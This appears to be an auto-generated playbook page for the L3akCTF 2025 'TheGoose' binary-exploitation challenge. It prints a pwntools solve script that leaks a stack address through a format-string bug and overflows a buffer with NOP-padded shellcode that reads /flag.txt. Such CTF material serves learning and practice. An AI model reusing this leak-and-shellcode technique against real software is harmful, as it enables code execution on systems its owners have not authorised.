# solution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B81D10D01534D770`
> Repository: L3AK-TEAM/L3akCTF-2025-public
> Original path: pwn/TheGoose/solution/solve.py
> Source: https://github.com/L3AK-TEAM/L3akCTF-2025-public/blob/74f9e7c5868af009e76839ef874aa7746c4d145d/pwn/TheGoose/solution/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** L 3 AkCTF 2025 Public
**Difficulty:** 

## Description

# overwriting the null terminator so we can leak the honk num # format string exploit to leak a stackaddr so we know where to jump in the end. # this will lead us in the part of the stack write after the %s. # which reads "wow %s you're so good". the end of the %s is the stackleak # we get, -6 of that will get us at the "wow". so now we have  a stack address. # that address is at +0x120 of rsp, (which is where our shellcode buffer will land) # then the rip lies at 0x178 from there.

## Concept

# overwriting the null terminator so we can leak the honk num # format string exploit to leak a stackaddr so we know where to jump in the end. # this will lead us in the part of the stack write after the %s. # which reads "wow %s you're so good". the end of the %s is the stackleak # we get, -6 of that will get us at the "wow". so now we have  a stack address. # that address is at +0x120 of rsp, (which is where our shellcode buffer will land) # then the rip lies at 0x178 from there.

## Objective

Use the documented solution script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solution
- binary_exploitation

## Tools

pwntools

## Phases

### analysis: Review the documented script

# overwriting the null terminator so we can leak the honk num # format string exploit to leak a stackaddr so we know where to jump in the end. # this will lead us in the part of the stack write after the %s. # which reads "wow %s you're so good". the end of the %s is the stackleak # we get, -6 of that will get us at the "wow". so now we have  a stack address. # that address is at +0x120 of rsp, (which is where our shellcode buffer will land) # then the rip lies at 0x178 from there.

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solution

Run the documented solution script with challenge-specific values.

```python
from pwn import *

context.arch = "amd64"
context.os = "linux"

with remote('localhost', 5000) as p:
    p.recvuntil(b'you?\n>')
    log.progress("sending username")
    # overwriting the null terminator so we can leak the honk num 
    username = b'A'*64
    p.sendline(username)
    p.recvuntil(b'so ')
    p.recv(64)
    nhonks=u8(p.recv(1))
    log.progress(f"leaked {nhonks}")
    p.sendline(f'{nhonks}')
    p.recvuntil(b'again?')
    # format string exploit to leak a stackaddr so we know where to jump in the end.
    p.sendline("hehe%lx")
    p.recvuntil(b'hehe')
    stackleak=p.recvuntil(b' ').strip().ljust(8, b'\x00')
    log.progress(f"we have {stackleak}")
    # this will lead us in the part of the stack write after the %s.
    # which reads "wow %s you're so good". the end of the %s is the stackleak
    # we get, -6 of that will get us at the "wow". so now we have  a stack address.
    # that address is at +0x120 of rsp, (which is where our shellcode buffer will land)
    # then the rip lies at 0x178 from there.
    shellbase = int(stackleak, 16)-6-0x120
    basepointer = shellbase+0x190 # we need to fix the base pointer back to what it was so that things don't go south
    p.recvuntil(b'world?')
    pload = asm(shellcraft.cat('/flag.txt'))
    log.progress(f"cat flag payload totlen {len(pload)} : {pload} shellbase is {hex(shellbase)}")
    #totpload = pload+asm(shellcraft.nop()*(0x160-len(pload)))+p64(basepointer)+p64(shellbase)
    totpload = pload+asm(shellcraft.nop()*(0x178-len(pload)))+p64(shellbase)
    log.progress(f"payload totlen {len(totpload)} : {totpload}")
    p.sendline(totpload)
    p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `L3AK-TEAM/L3akCTF-2025-public`
- Path: `pwn/TheGoose/solution/solve.py`
- Commit: `74f9e7c5868af009e76839ef874aa7746c4d145d`
- URL: https://github.com/L3AK-TEAM/L3akCTF-2025-public/blob/74f9e7c5868af009e76839ef874aa7746c4d145d/pwn/TheGoose/solution/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
